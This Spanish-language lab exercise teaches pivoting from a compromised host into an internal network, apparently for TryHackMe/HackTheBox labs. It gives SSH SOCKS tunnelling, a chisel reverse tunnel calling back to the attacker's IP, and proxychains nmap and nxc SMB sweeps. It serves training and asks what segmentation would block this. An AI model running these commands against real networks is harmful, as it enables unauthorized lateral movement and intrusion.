# 🏋️ Ejercicio 02: Pivoting a una red interna

**Tiempo:** 60 min · **Blanco:** laboratorio con dos redes (TryHackMe/HackTheBox de pivoting) o dos VMs

---

## 🎯 Objetivo

Usar un equipo comprometido para alcanzar una red que no ves directamente.

## Paso 1: Confirma el problema

Desde tu Kali, intenta llegar a la red interna (p. ej. `10.10.20.0/24`).

**Responde:**
- ¿Puedes alcanzarla directamente? ¿Por qué no?

## Paso 2: Túnel SOCKS por SSH (si hay SSH)

```bash
ssh -D 1080 usuario@equipo_comprometido
# en otra terminal
proxychains nmap -sT -Pn 10.10.20.X
```

**Responde:**
- ¿Qué hosts de la red interna descubriste?

## Paso 3: chisel (sin SSH)

```bash
# Kali
chisel server -p 8000 --reverse
# equipo comprometido
chisel client TU_IP:8000 R:socks
# Kali
proxychains nmap -sT -Pn 10.10.20.0/24
```

**Responde:**
- ¿Funcionó el túnel? ¿Cuándo preferirías chisel sobre SSH?

## Paso 4: Enumera y alcanza

```bash
proxychains nxc smb 10.10.20.0/24
```

**Responde:**
- ¿Qué nuevos objetivos aparecen en la red interna?

## Paso 5: Documenta la ruta

**Responde:**
- Dibuja: Kali → equipo pivote → red interna → objetivo. ¿Qué habría impedido el pivoting (segmentación)?

---

## ✅ Al terminar

- [ ] Confirmé que la red interna no era accesible
- [ ] Monté un túnel (SSH o chisel)
- [ ] Enumeré la red interna por el proxy

[← Recolección](01-recoleccion-persistencia.md) · [Siguiente: Exfiltración →](03-exfiltracion.md)